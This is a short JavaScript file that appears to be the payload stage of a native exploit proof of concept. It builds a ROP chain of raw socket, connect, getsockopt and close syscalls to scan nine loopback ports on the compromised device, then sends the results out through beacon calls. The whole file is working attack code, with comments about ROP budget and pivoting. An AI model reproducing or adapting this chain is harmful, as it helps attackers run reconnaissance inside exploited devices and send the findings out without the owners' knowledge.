function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

function poc_notify(request) {
  return poc_call(native_context.targets.notify_fn, [0, request, 0xc30, 0]);
}

// Loopback recon, frame 1: control-plane suspects. The chain's ROP budget
// is 0x1800 bytes (~40 calls), so this pivot covers 9 ports with the
// blocking-connect form (loopback completes synchronously, fcntl dropped).
function poc_run() {
  const FD = 5;
  const PORTS = [9295, 9296, 9297, 41800, 987, 9302, 8443, 3128, 443];
  const N = PORTS.length;

  const sa = malloc(16 * N);
  const err = malloc(8 * N);
  const lens = malloc(8 * N);

  for (let i = 0; i < N; i++) {
    const p = sa + 16 * i;
    write16(p, 2);
    write16(p + 2, ((PORTS[i] >> 8) | (PORTS[i] << 8)) & 0xffff);
    write32(p + 4, 0x0100007f);
    write32(err + 8 * i, 0xdead);
    write32(lens + 8 * i, 4);
  }

  const plan = [];
  for (let i = 0; i < N; i++) {
    plan.push(poc_syscall(0x61, [2, 1, 0]));
    plan.push(poc_syscall(0x62, [FD, sa + 16 * i, 16]));
    plan.push(poc_syscall(0x76, [FD, 0xffff, 4, err + 8 * i, lens + 8 * i]));
    plan.push(poc_syscall(0x6, [FD]));
  }

  setTimeout(() => {
    try {
      const r = [];
      for (let i = 0; i < N; i++) {
        r.push(PORTS[i] + ':e0x' + read32(err + 8 * i).toString(16));
      }
      beacon('LOOP1', r.join('|'));
      flush_beacons();
    } catch (e) {
      beacon('LOOP_ERR', String(e));
      flush_beacons();
    }
  }, 2000);

  return plan;
}
